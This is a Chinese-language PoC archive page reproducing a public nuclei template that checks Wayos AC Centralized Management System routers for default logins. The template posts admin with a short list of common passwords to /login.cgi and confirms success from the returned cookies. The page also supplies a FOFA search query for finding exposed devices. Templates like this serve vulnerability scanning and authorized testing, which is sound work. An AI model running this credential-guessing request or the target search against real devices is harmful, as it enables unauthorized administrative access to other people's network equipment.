---
title: 'ac-default-login: AC Centralized Management System - Default password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: AC Centralized Management System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/wayos/ac-weak-login.yaml
biupoc_url: https://poc.biu.life/ti/fmIToLgCMjT6n1hHvtxETwGm5eAu5FVYqRJsE_HznPN72gIQmXXCqNLdIJCKB-Nvt0nmAY94Xsl7EKvuW67AOcZiQnEtX3wi-kYRwv_Cyh4-a31rW7h7KQ
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/wayos/ac-weak-login.yaml
- https://github.com/mastersir-lab/nuclei-yaml-poc/blob/main/wayos-ac-centralized-management-system-default-weak-password.yaml
- https://s4e.io/tools/ac-centralized-management-system-default-login-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/d-link/dlink-centralized-default-login.yaml
- https://github.com/emadshanab/Goby-POC4/blob/main/D_Link_AC_Centralized_management_system__Default_weak_password.json
---

# ac-default-login: AC Centralized Management System - Default password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fmIToLgCMjT6n1hHvtxETwGm5eAu5FVYqRJsE_HznPN72gIQmXXCqNLdIJCKB-Nvt0nmAY94Xsl7EKvuW67AOcZiQnEtX3wi-kYRwv_Cyh4-a31rW7h7KQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：AC Centralized Management System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

AC Centralized Management System default login credentials were discovered.

## PoC

```yaml
id: ac-default-login

info:
  name: AC Centralized Management System - Default password
  author: SleepingBag945
  severity: high
  description: |
    AC Centralized Management System default login credentials were discovered.
  reference:
    - https://github.com/Ershu1/2021_Hvv/blob/main/Wayos%20AC%E9%9B%86%E4%B8%AD%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E5%BC%B1%E5%8F%A3%E4%BB%A4.md
    - https://github.com/chaitin/xray/blob/master/pocs/secnet-ac-default-password.yml
  metadata:
    verified: "true"
    max-request: 1
    fofa-query: 'title="安网科技-智能路由系统"'
  tags: ways-ac,default-login,vuln

http:
  - raw:
      - |
        POST /login.cgi HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        user={{username}}&password={{ password }}&Submit=%E7%99%BB%E5%BD%95

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin
        - 123456
        - 12345678
        - password
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - "ac_userid=admin"
          - "ac_passwd="
        condition: and

      - type: word
        part: body
        words:
          - "window.open"
          - "text/javascript"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502200687b98d2c14cb4ee0bb91f2f6addc31ffd1962fd0e5c87392e837ae31d7448f0221009e9f70562d312a1dbf804ba39cf511ffd72a734befdf4aff193d07c2cfd0c9a2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ac-default-login-ac-centralized-management-system-default-password.yaml`](../../pocs/2025/2025_ac-default-login-ac-centralized-management-system-default-password.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/wayos/ac-weak-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/wayos/ac-weak-login.yaml
- https://github.com/mastersir-lab/nuclei-yaml-poc/blob/main/wayos-ac-centralized-management-system-default-weak-password.yaml
- https://s4e.io/tools/ac-centralized-management-system-default-login-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/d-link/dlink-centralized-default-login.yaml
- https://github.com/emadshanab/Goby-POC4/blob/main/D_Link_AC_Centralized_management_system__Default_weak_password.json
